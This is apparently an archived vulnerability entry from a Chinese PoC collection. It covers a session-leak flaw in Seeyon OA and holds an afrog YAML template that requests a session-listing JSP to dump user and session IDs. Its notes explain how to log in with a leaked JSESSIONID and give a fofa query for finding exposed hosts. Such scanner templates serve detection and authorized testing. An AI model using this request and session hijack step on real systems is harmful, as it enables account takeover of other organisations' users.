---
title: 'seeyon-session-leak: Seeyon session leakage'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: Seeyon
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/seeyon-session-leak.yaml
biupoc_url: https://poc.biu.life/ti/deRFMkynxL9pDAJVTWh_0rj5u8u7qNNaObFRudm6zWpdn6asapiIJfS_1l5C70B2_k1X-eEv1A
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/zhiyuan-oa-session-leak.yaml
- https://github.com/chaitin/xray/blob/f90cf321bc4d294bbf6625a9c4853f3bfdf0a384/pocs/seeyon-oa-cookie-leak.yml
- https://blog.csdn.net/xiru9972/article/details/115348571
- https://www.ddosi.org/afrog/
- https://mygit.osfipin.com/release/51966753
- https://gitextract.com/qi4L/qscan
- https://nvd.nist.gov/view/vuln/detail?vulnId=CVE-2021-4461
- https://www.vulncheck.com/advisories/seeyon-zhiyuan-oa-web-application-system-authentication-bypass
---

# seeyon-session-leak: Seeyon session leakage

> 数据来源：[BiuPoC](https://poc.biu.life/ti/deRFMkynxL9pDAJVTWh_0rj5u8u7qNNaObFRudm6zWpdn6asapiIJfS_1l5C70B2_k1X-eEv1A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Seeyon
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

确定漏洞，使用session登录主页即可 (http://x.x.x.x/yyoa/portal/portalIndex.jsp), Cookie(JSESSIONID=XXXXXXXXXXXXXXXXXXXXXXXXXX)fofa: "app=\"Seeyon-A8\""

## PoC

```yaml
id: seeyon-session-leak

info:
  name: Seeyon session leakage
  author: sakura404x
  severity: high
  verified: true
  description: |-
    确定漏洞，使用session登录主页即可 (http://x.x.x.x/yyoa/portal/portalIndex.jsp), Cookie(JSESSIONID=XXXXXXXXXXXXXXXXXXXXXXXXXX)
    fofa: "app=\"Seeyon-A8\""
  reference:
    - https://mp.weixin.qq.com/s/V1bp8NedoNULf4G4cq8X1g
  tags: seeyon,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /yyoa/ext/https/getSessionList.jsp?cmd=getAll
    expression: response.status == 200 && response.body.bcontains(b"<usrID>") && response.body.bcontains(b"<sessionID>")
expression: r0()
```

独立文件：[`pocs/2025/2025_seeyon-session-leak-seeyon-session-leakage.yaml`](../../pocs/2025/2025_seeyon-session-leak-seeyon-session-leakage.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/seeyon-session-leak.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/zhiyuan-oa-session-leak.yaml
- https://github.com/chaitin/xray/blob/f90cf321bc4d294bbf6625a9c4853f3bfdf0a384/pocs/seeyon-oa-cookie-leak.yml
- https://blog.csdn.net/xiru9972/article/details/115348571
- https://www.ddosi.org/afrog/
- https://mygit.osfipin.com/release/51966753
- https://gitextract.com/qi4L/qscan
- https://nvd.nist.gov/view/vuln/detail?vulnId=CVE-2021-4461
- https://www.vulncheck.com/advisories/seeyon-zhiyuan-oa-web-application-system-authentication-bypass
